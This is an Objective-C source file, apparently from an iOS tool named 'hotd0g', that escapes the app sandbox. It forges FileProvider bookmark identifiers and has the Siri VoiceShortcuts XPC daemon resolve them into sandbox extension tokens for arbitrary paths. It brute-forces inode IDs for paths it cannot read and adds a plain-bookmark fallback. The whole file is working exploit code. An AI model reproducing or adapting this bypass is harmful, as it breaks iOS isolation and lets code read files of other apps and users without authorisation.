    if (HDBookmarkFor([docs stringByAppendingPathComponent:@"com~apple~CloudDocs"], &cloudBM, NULL) &&
        HDCarrierFromBookmark(cloudBM, NULL, NULL)) return YES;
    if ([[NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL] count]) return YES;
    return NO;
}

void HDReset(void)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    [gConnection invalidate];
    gConnection = nil;
    gProxy = nil;
    gConnected = NO;
    gLastConnectFailure = 0;
    gCarrierBM = nil;
    gCarrierBlob = nil;
    gCarrierSearched = NO;
    gLastCarrierAttempt = 0;
    [gFailedPaths removeAllObjects];
    gStatus = nil;
    [lock unlock];
}

#pragma mark - connection

typedef struct __SecTask *HDSecTaskRef;
extern HDSecTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(HDSecTaskRef task, CFStringRef entitlement, CFErrorRef *error);
extern CFStringRef SecTaskCopySigningIdentifier(HDSecTaskRef task, CFErrorRef *error);

static BOOL HDBoolEntitlement(CFStringRef key)
{
    HDSecTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return NO;
    CFTypeRef value = SecTaskCopyValueForEntitlement(task, key, NULL);
    CFRelease(task);
    if (!value) return NO;
    BOOL on = (CFGetTypeID(value) == CFBooleanGetTypeID()) && CFBooleanGetValue((CFBooleanRef)value);
    CFRelease(value);
    return on;
}

// The bundle ID siriactionsd identifies a client by: the part after the team
// ID of the application-identifier entitlement ("TEAMID.bundle.id"), or the
// code-signing identifier when there is none. nil when neither is there.
static NSString *HDSiriClientBundleID(NSString *applicationIdentifier, NSString *signingIdentifier)
{
    if (applicationIdentifier.length) {
        NSRange dot = [applicationIdentifier rangeOfString:@"."];
        if (dot.location == NSNotFound) return applicationIdentifier;
        NSString *bundle = [applicationIdentifier substringFromIndex:NSMaxRange(dot)];
        return bundle.length ? bundle : nil;
    }
    return signingIdentifier.length ? signingIdentifier : nil;
}

// siriactionsd only lets a third-party app connect when LaunchServices has a
// record under the bundle ID in its signature. A signer that writes another ID
// into application-identifier than the one the app is installed under, or an
// app iOS has not registered yet, gets the connection cut off (XPC interrupted,
// then 4097). Returns the reason for the user, or nil when the signature fits.
static NSString *HDIdentityProblem(void)
{
    NSString *appID = nil, *signing = nil;
    HDSecTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (task) {
        CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("application-identifier"), NULL);
        if (value && CFGetTypeID(value) == CFStringGetTypeID()) appID = CFBridgingRelease(value);
        else if (value) CFRelease(value);
        CFStringRef identifier = SecTaskCopySigningIdentifier(task, NULL);
        if (identifier) signing = CFBridgingRelease(identifier);
        CFRelease(task);
    }
    NSString *seen = HDSiriClientBundleID(appID, signing);
    NSString *installed = NSBundle.mainBundle.bundleIdentifier ?: @"";
    HDLog(@"the Siri Shortcuts service identifies this app as \"%@\" (from %@), installed as \"%@\"",
           seen ?: @"(nothing)",
           appID.length ? [NSString stringWithFormat:@"application-identifier %@", appID]
                        : signing.length ? @"the signing identifier" : @"neither application-identifier nor signing identifier",
           installed);
    if (!seen.length)
        return NSLocalizedString(@"The Siri Shortcuts service only answers apps it can identify, and this app's signature has neither an application-identifier nor a signing identifier. Sign it again with another tool.", nil);
    if (installed.length && ![seen isEqualToString:installed])
        return [NSString stringWithFormat:NSLocalizedString(@"The Siri Shortcuts service only answers installed apps. It identifies this app by its signature as \"%@\", but the app is installed as \"%@\". Sign it again so that the application-identifier matches the bundle ID.", nil), seen, installed];
    return nil;
}

static void HDLoadFrameworks(void)
{
    // So the daemon's real VCVoiceShortcutManagerXPCInterface protocol is defined
    // in this process and the wire signature cannot be ours to get wrong.
    // Failures are harmless: the local declaration is the fallback.
    static const char *const frameworks[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(frameworks) / sizeof(frameworks[0]); i++)
        (void)dlopen(frameworks[i], RTLD_NOW | RTLD_LOCAL);
}

static int HDMachLookupStatus(void)
{
    typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
    static sandbox_check_fn check;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ check = (sandbox_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check"); });
    if (!check) return -1;
    // SANDBOX_FILTER_GLOBAL_NAME = 2, with no extra flags.
    return check(getpid(), "mach-lookup", 2, "com.apple.siri.VoiceShortcuts.xpc");
}

// One probe connection, using the daemon's real protocol when available and a
// local declaration otherwise. Returns the live connection and proxy only after
// the daemon actually replied: a proxy object is never nil, so a bare
// "remoteObjectProxy" is not evidence that the service is reachable.
static BOOL HDProbeConnection(BOOL useLocalProtocol, NSData *selfBM,
                              id *outConn, id<HDVoiceShortcuts> *outProxy,
                              NSString **outError, NSInteger *outCode)
{
    Class connClass = NSClassFromString(@"NSXPCConnection");
    Class ifaceClass = NSClassFromString(@"NSXPCInterface");
    if (!connClass || !ifaceClass) {
        if (outError) *outError = @"NSXPCConnection unavailable";
        return NO;
    }
    id<HDXPCConnection> conn = [(id<HDXPCConnection>)[connClass alloc]
        initWithMachServiceName:@"com.apple.siri.VoiceShortcuts.xpc" options:0];
    if (!conn) {
        if (outError) *outError = @"could not open com.apple.siri.VoiceShortcuts.xpc";
        return NO;
    }
    Protocol *real = useLocalProtocol ? nil : NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    id<HDXPCInterface> iface = [(id<HDXPCInterface>)ifaceClass
        interfaceWithProtocol:real ?: @protocol(HDVoiceShortcuts)];
    if (!real) {
        Class wrapper = NSClassFromString(@"FPSandboxingURLWrapper");
        SEL resolve = @selector(resolveBookmarkData:completion:);
        if (wrapper) {
            [iface setClasses:[NSSet setWithObject:wrapper] forSelector:resolve argumentIndex:0 ofReply:YES];
        }
    }
    conn.remoteObjectInterface = (NSXPCInterface *)iface;
    const void *identity = (__bridge const void *)(id)conn;
    [conn setInterruptionHandler:^{
        HDLog(@"VoiceShortcuts XPC interrupted");
    }];
    [conn setInvalidationHandler:^{
        NSRecursiveLock *lock = HDLock();
        [lock lock];
        if ((__bridge const void *)gConnection == identity) {
            gProxy = nil;
            gConnection = nil;
            gConnected = NO;
        }
        [lock unlock];
        HDLog(@"VoiceShortcuts XPC invalidated");
    }];
    [conn resume];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    __block NSError *xpcError = nil;
    id<HDVoiceShortcuts> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        if (!xpcError) xpcError = error;
        dispatch_semaphore_signal(sem);
    }];
    @try {
        [proxy resolveBookmarkData:HDOutgoingBookmark(selfBM, YES) completion:^(FPSandboxingURLWrapper *__unused wrapper, NSData *__unused reply, NSError *error) {
            replied = YES;
            if (error && !xpcError) xpcError = error;
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) {
        if (outError) *outError = [NSString stringWithFormat:@"resolveBookmarkData raised: %@", ex.reason ?: ex.name];
        [conn invalidate];
        return NO;
    }
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3 * NSEC_PER_SEC))) != 0;
    if (timedOut || !replied || xpcError) {
        if (outCode) *outCode = xpcError ? xpcError.code : (timedOut ? -1001 : -1);
        if (outError) {
            *outError = timedOut ? @"VoiceShortcuts XPC timed out (3s)"
                : xpcError ? [NSString stringWithFormat:@"%@ (%ld)", xpcError.domain, (long)xpcError.code]
                           : @"VoiceShortcuts XPC did not reply";
        }
        [conn invalidate];
        return NO;
    }
    if (outConn) *outConn = (id)conn;
    if (outProxy) *outProxy = proxy;
    return YES;
}

// Connect and prove the daemon answers. A failure is retried after a short
// delay (a cold siriactionsd) and once more with the local protocol (the real
// protocol can be absent on some releases). The result is remembered, so a
// broken signature does not make every grant wait.
static BOOL HDConnectInternal(NSString **outError)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    if (gConnected && gConnection && gProxy) {
        [lock unlock];
        return YES;
    }
    CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
    if (gLastConnectFailure && now - gLastConnectFailure < kHDConnectRetry) {
        [lock unlock];
        return NO;
    }
    [lock unlock];

    HDLoadFrameworks();
    NSString *tmp = NSTemporaryDirectory() ?: NSHomeDirectory();
    NSData *selfBM = nil;
    if (!HDBookmarkFor(tmp, &selfBM, NULL) || !selfBM.length) {
        HDSetStatus(NSLocalizedString(@"connection failed: could not bookmark the app's own folder", nil));
        if (outError) *outError = @"self bookmark failed";
        return NO;
    }
    int mach = HDMachLookupStatus();
    if (mach > 0) HDLog(@"sandbox_check(mach-lookup com.apple.siri.VoiceShortcuts.xpc) = denied (%d)", mach);

    id conn = nil;
    id<HDVoiceShortcuts> proxy = nil;
    NSString *error = nil;
    NSInteger code = 0;
    BOOL ok = HDProbeConnection(NO, selfBM, &conn, &proxy, &error, &code);
    if (!ok) {
        // A cold siriactionsd can interrupt the first connection (4097).
        usleep(code == 4097 ? 150000 : 300000);
        ok = HDProbeConnection(NO, selfBM, &conn, &proxy, &error, &code);
        if (!ok) ok = HDProbeConnection(YES, selfBM, &conn, &proxy, &error, &code);
    }

    if (!ok) {
        BOOL hasSiri = HDBoolEntitlement(CFSTR("com.apple.developer.siri"));
        BOOL hasDev = HDBoolEntitlement(CFSTR("get-task-allow"));
        BOOL hasProto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil;
        NSString *identity = code == 4097 ? HDIdentityProblem() : nil;
        NSString *detail = [NSString stringWithFormat:@"%@ [siri=%d dev=%d proto=%d sb=%d]",
                            error ?: @"VoiceShortcuts XPC failed", hasSiri ? 1 : 0, hasDev ? 1 : 0,
                            hasProto ? 1 : 0, mach];
        HDLog(@"VoiceShortcuts XPC %@", detail);
        HDSetStatus(identity ? [NSString stringWithFormat:NSLocalizedString(@"connection failed: %@ — %@", nil), detail, identity]
                             : [NSString stringWithFormat:NSLocalizedString(@"connection failed: %@", nil), detail]);
        if (outError) *outError = identity ? [NSString stringWithFormat:@"%@ — %@", detail, identity] : detail;
        [lock lock];
        gLastConnectFailure = CFAbsoluteTimeGetCurrent();
        gConnected = NO;
        [lock unlock];
        return NO;
    }

    [lock lock];
    gConnection = conn;
    gProxy = proxy;
    gConnected = YES;
    gLastConnectFailure = 0;
    [lock unlock];
    HDLog(@"connected to VoiceShortcuts");
    HDSetStatus(NSLocalizedString(@"connected to the Siri Shortcuts service", nil));
    return YES;
}

BOOL HDConnect(NSString **error)
{
    return HDConnectInternal(error);
}

BOOL HDServiceAnswering(void)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    BOOL connected = gConnected;
    [lock unlock];
    if (connected) return YES;
    return HDConnectInternal(NULL);
}

#pragma mark - resolving

// One synchronous resolveBookmarkData: round trip. Returns the scope token (the
// sandbox extension) and the path the daemon resolved to, or nil.
static BOOL HDResolveBookmark(NSData *bm, NSString **outPath, NSData **outScope,
                              NSTimeInterval timeout, NSString **outError)
{
    if (outPath) *outPath = nil;
    if (outScope) *outScope = nil;
    if (!bm.length) {
        if (outError) *outError = @"empty bookmark";
        return NO;
    }
    if (!HDConnectInternal(outError)) return NO;
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    id<HDXPCConnection> connection = gConnection;
    [lock unlock];
    if (!connection) {
        if (outError) *outError = @"no VoiceShortcuts connection";
        return NO;
    }

    __block NSData *scope = nil;
    __block NSString *path = nil;
    __block NSData *promiseScope = nil;
    __block NSData *originalScope = nil;
    __block NSError *resolveError = nil;
    __block NSString *kvcError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    // A proxy of its own: an NSXPC call either replies or runs the proxy's error
    // handler. The shared proxy's handler belongs to the connection probe, so a
    // service that died during this call would otherwise only be noticed by timeout.
    __block NSError *connectionError = nil;
    id<HDVoiceShortcuts> proxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        connectionError = error;
        dispatch_semaphore_signal(sem);
    }];
    @try {
        [proxy resolveBookmarkData:HDOutgoingBookmark(bm, NO) completion:^(FPSandboxingURLWrapper *wrapper, NSData *__unused reply, NSError *error) {
            id w = (id)wrapper;
            if (w) {
                // Types are checked: the reply comes from another process. Each
                // optional key is read on its own, because older wrappers lack
                // the promised-file and original-document keys.
                @try {
                    id t = [w valueForKey:@"scope"];
                    if ([t isKindOfClass:NSData.class]) scope = t;
                    id u = [w valueForKey:@"url"];
                    if ([u isKindOfClass:NSURL.class]) path = [u path];
                } @catch (NSException *ex) {
                    kvcError = ex.reason;
                }
                @try {
                    id p = [w valueForKey:@"promiseScope"];
                    if ([p isKindOfClass:NSData.class]) promiseScope = p;
                } @catch (NSException *__unused ex) {}
                @try {
                    id o = [[w valueForKey:@"originalDocumentURLWrapper"] valueForKey:@"scope"];
                    if ([o isKindOfClass:NSData.class]) originalScope = o;
                } @catch (NSException *__unused ex) {}
            }
            if (error) resolveError = error;
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) {
        if (outError) *outError = [NSString stringWithFormat:@"resolveBookmarkData raised: %@", ex.reason ?: ex.name];
        return NO;
    }
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0;
    if (timedOut || connectionError) {
        // The service is gone or not answering. Drop the connection so the
        // following grants fail at once instead of waiting out the timeout.
        NSString *reason = timedOut ? [NSString stringWithFormat:@"no reply within %.0f s", timeout]
            : [NSString stringWithFormat:@"%@ %ld", connectionError.domain, (long)connectionError.code];
        HDLog(@"resolveBookmarkData failed (%@); dropping the connection", reason);
        [lock lock];
        if ((id)gConnection == (id)connection) {
            gProxy = nil;
            gConnection = nil;
        }
        gConnected = NO;
        gLastConnectFailure = CFAbsoluteTimeGetCurrent();
        [lock unlock];
        [connection invalidate];
        HDSetStatus([NSString stringWithFormat:NSLocalizedString(@"connection lost: %@", nil), reason]);
        if (outError) *outError = timedOut ? @"resolveBookmarkData got no reply" : reason;
        return NO;
    }
    // The wrapper can carry two more extensions (a promised file, the original
    // document); consume them so the grant is complete.
    if (promiseScope.length) HDHoldExtra(HDConsumeScope(promiseScope));
    if (originalScope.length) HDHoldExtra(HDConsumeScope(originalScope));
    if (!scope.length) {
        NSString *reason = kvcError.length ? kvcError
            : resolveError ? [NSString stringWithFormat:@"%@ %ld", resolveError.domain, (long)resolveError.code]
                           : @"no scope token in reply";
        if (outError) *outError = reason;
        return NO;
    }
    if (outPath) *outPath = path;
    if (outScope) *outScope = scope;
    return YES;
}

// Forge "fp:/<blob>/<provider>/<domain>/<item>", resolve it and consume the
// token. Returns the handle (>= 0) and the resolved path, or a negative code.
static int64_t HDResolveItem(NSString *provider, NSString *domain, NSString *item, NSString **outPath)
{
    if (outPath) *outPath = nil;
    NSData *carrier = nil;
    NSString *blob = nil;
    if (!HDCarrier(&carrier, &blob)) return HDGrantCodeNoToken;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain ?: @"", item];
    NSData *forged = HDBookmarkRebuild(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged) return HDGrantCodeNoToken;
    NSString *resolved = nil;
    NSData *scope = nil;
    if (!HDResolveBookmark(forged, &resolved, &scope, kHDResolveTimeout, NULL)) return HDGrantCodeNoToken;
    int64_t handle = HDConsumeScope(scope);
    if (handle < 0) return HDGrantCodeTokenUseless;
    if (outPath) *outPath = resolved;
    return handle;
}

static NSMutableDictionary<NSString *, NSNumber *> *gKnownInodes = nil;

// LocalStorage resolves fid=<inode>. The inode comes from lstat when the
// path's metadata is readable; otherwise the tree is walked down from the
// data-volume home, granting each directory so the next component can be listed.
static unsigned long long HDInode(NSString *path)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0 && st.st_ino) return st.st_ino;

    NSRecursiveLock *lock = HDLock();
    [lock lock];
    if (!gKnownInodes) gKnownInodes = [NSMutableDictionary new];
    NSNumber *known = gKnownInodes[path];
    [lock unlock];
    if (known.unsignedLongLongValue) return known.unsignedLongLongValue;

    unsigned long long curIno = 0;
    NSString *curPath = nil;
    // The boot-root search probes up to 512 inode ids, each an XPC round trip.
    // Stop after a wall-clock budget, so a slow daemon fails fast.
    CFAbsoluteTime deadline = CFAbsoluteTimeGetCurrent() + 8.0;
    for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
        if (!HDUnder(path, boot)) continue;
        NSNumber *rootKnown = nil;
        [lock lock];
        rootKnown = gKnownInodes[boot];
        [lock unlock];
        if (rootKnown.unsignedLongLongValue) {
            curIno = rootKnown.unsignedLongLongValue;
            curPath = boot;
            break;
        }
        struct stat bootStat;
        if (lstat(boot.fileSystemRepresentation, &bootStat) == 0 && bootStat.st_ino) {
            curIno = bootStat.st_ino;
            curPath = boot;
            [lock lock];
            gKnownInodes[boot] = @(bootStat.st_ino);
            [lock unlock];
            break;
        }
        for (unsigned long long i = 1; i <= 512; i++) {
            if (CFAbsoluteTimeGetCurrent() > deadline) {
                HDLog(@"inode search for %@ gave up after the time budget (daemon too slow)", boot);
                break;
            }
            NSString *resolved = nil;
            int64_t handle = HDResolveItem(kHDLocalStorageProvider, @"",
                                           [NSString stringWithFormat:@"fid=%llu", i], &resolved);
            if (handle < 0) continue;
            BOOL match = [HDNormalize(resolved ?: @"") isEqualToString:boot];
            HDReleaseHandle(handle);
            if (match) {
                curIno = i;
                curPath = boot;
                [lock lock];
                gKnownInodes[boot] = @(i);
                [lock unlock];
                break;
            }
        }
        if (curPath) break;
    }
    if (!curPath) return 0;

    NSUInteger start = curPath.pathComponents.count;
    NSArray<NSString *> *comps = path.pathComponents;
    for (NSUInteger i = start; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *nextPath = [curPath stringByAppendingPathComponent:want];
        [lock lock];
        NSNumber *step = gKnownInodes[nextPath];
        [lock unlock];
        if (step.unsignedLongLongValue) {
            curIno = step.unsignedLongLongValue;
            curPath = nextPath;
            continue;
        }
        struct stat child;
        if (lstat(nextPath.fileSystemRepresentation, &child) == 0 && child.st_ino) {
            curIno = child.st_ino;
            curPath = nextPath;
            [lock lock];
            gKnownInodes[curPath] = @(curIno);
            [lock unlock];
            continue;
        }
        NSString *ignored = nil;
        int64_t parent = HDResolveItem(kHDLocalStorageProvider, @"",
                                       [NSString stringWithFormat:@"fid=%llu", curIno], &ignored);
        if (parent < 0) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) {
            HDReleaseHandle(parent);
            return 0;
        }
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) {
                next = e->d_ino;
                break;
            }
        }
        closedir(d);
        HDReleaseHandle(parent);
        if (!next) return 0;
        curIno = next;
        curPath = nextPath;
        [lock lock];
        gKnownInodes[curPath] = @(curIno);
        [lock unlock];
    }
    return curIno;
}

static int64_t HDTryPhotos(NSString *canonical, NSString **outError)
{
    NSString *item = HDPhotosItem(canonical);
    if (!item) {
        if (outError) *outError = @"not a Pictures/Containers path";
        return HDGrantCodeUnsupportedPath;
    }
    int64_t handle = HDResolveItem(kHDPhotosProvider, @"", item, NULL);
    if (handle < 0) {
        if (outError) *outError = @"PhotosFileProvider refused";
        return handle;
    }
    if (!HDOpenable(canonical)) {
        if (outError) *outError = @"token didn't open the path";
        HDReleaseHandle(handle);
        return HDGrantCodeTokenUseless;
    }
    return handle;
}

static int64_t HDTryFid(NSString *canonical, NSString **outError)
{
    unsigned long long ino = HDInode(canonical);
    if (!ino) {
        if (outError) *outError = @"inode unknown";
        return HDGrantCodeInodeUnknown;
    }
    int64_t handle = HDResolveItem(kHDLocalStorageProvider, @"",
                                   [NSString stringWithFormat:@"fid=%llu", ino], NULL);
    if (handle < 0) {
        if (outError) *outError = [NSString stringWithFormat:@"LocalStorage fid=%llu refused", ino];
        return handle;
    }
    if (!HDOpenable(canonical)) {
        if (outError) *outError = [NSString stringWithFormat:@"fid=%llu token didn't open the path", ino];
        HDReleaseHandle(handle);
        return HDGrantCodeTokenUseless;
    }
    return handle;
}

// The daemon can resolve a plain bookmark of a path it can reach even when no
// FileProvider identifier can be made for it.
static int64_t HDTryPlain(NSString *canonical, NSString **outError)
{
    NSData *bm = nil;
    NSError *e = nil;
    if (!HDBookmarkFor(canonical, &bm, &e) || !bm.length) {
        if (outError) *outError = [NSString stringWithFormat:@"bookmark failed (%@ %ld)", e.domain, (long)e.code];
        return HDGrantCodeNoToken;
    }
    NSData *scope = nil;
    NSString *path = nil;
    if (!HDResolveBookmark(bm, &path, &scope, kHDResolveTimeout, outError)) return HDGrantCodeNoToken;
    int64_t handle = HDConsumeScope(scope);
    if (handle < 0) {
        if (outError) *outError = @"token could not be consumed";
        return HDGrantCodeTokenUseless;
    }
    if (!HDOpenable(canonical)) {
        if (outError) *outError = @"plain bookmark token didn't open the path";
        HDReleaseHandle(handle);
        return HDGrantCodeTokenUseless;
    }
    return handle;
}

int64_t HDGrant(NSString *path, NSString **error)
{
    NSString *canonical = HDNormalize(path);
    if (!HDSupportsPath(canonical)) {
        if (error) *error = @"path is outside the roots hotd0g reaches";
        return HDGrantCodeUnsupportedPath;
    }
    struct stat st;
    if (lstat(canonical.fileSystemRepresentation, &st) != 0) {
        if (error) *error = [NSString stringWithFormat:@"path does not exist (errno %d)", errno];
        return HDGrantCodeUnsupportedPath;
    }
    if (HDPathRecentlyFailed(canonical)) {
        if (error) *error = @"this path failed a moment ago; retrying shortly";
        return HDGrantCodeNoToken;
    }
    if (!HDConnectInternal(NULL)) {
        HDNoteFailure(canonical);
        if (error) *error = HDStatus();
        return HDGrantCodeServiceUnreachable;
    }

    int64_t handle = -1;
    NSString *photosError = nil, *fidError = nil, *plainError = nil;
    // The forged routes need a carrier. The plain bookmark does not: on some
    // releases the daemon resolves it with no carrier at all, so it is always
    // tried. Without a carrier the forged routes are skipped instead of failing
    // once per folder.
    BOOL carrier = HDCarrier(NULL, NULL);
    if (carrier) {
        handle = HDTryPhotos(canonical, &photosError);
        if (handle < 0) handle = HDTryFid(canonical, &fidError);
    } else {
        photosError = fidError = @"no carrier";
    }
    if (handle < 0) handle = HDTryPlain(canonical, &plainError);

    if (handle >= 0) {
        HDSetStatus([NSString stringWithFormat:NSLocalizedString(@"active (%@)", nil), canonical.lastPathComponent ?: canonical]);
        HDLog(@"granted %@%@", canonical, carrier ? @"" : @" (plain bookmark, no carrier)");
        return handle;
    }
    HDNoteFailure(canonical);
    NSString *detail = [NSString stringWithFormat:NSLocalizedString(@"grant failed for %@ (photos=%@, fid=%@, plain=%@)", nil),
                        canonical, photosError ?: @"skip", fidError ?: @"skip", plainError ?: @"skip"];
    if (!carrier) {
        HDSetStatus(NSLocalizedString(@"no FileProvider carrier, and the plain bookmark route is refused on this iOS version; choose a folder under On My iPhone", nil));
    } else {
        HDSetStatus(detail);
    }
    HDLog(@"%@", detail);
    if (error) *error = detail;
    return handle < 0 ? handle : HDGrantCodeNoToken;
}
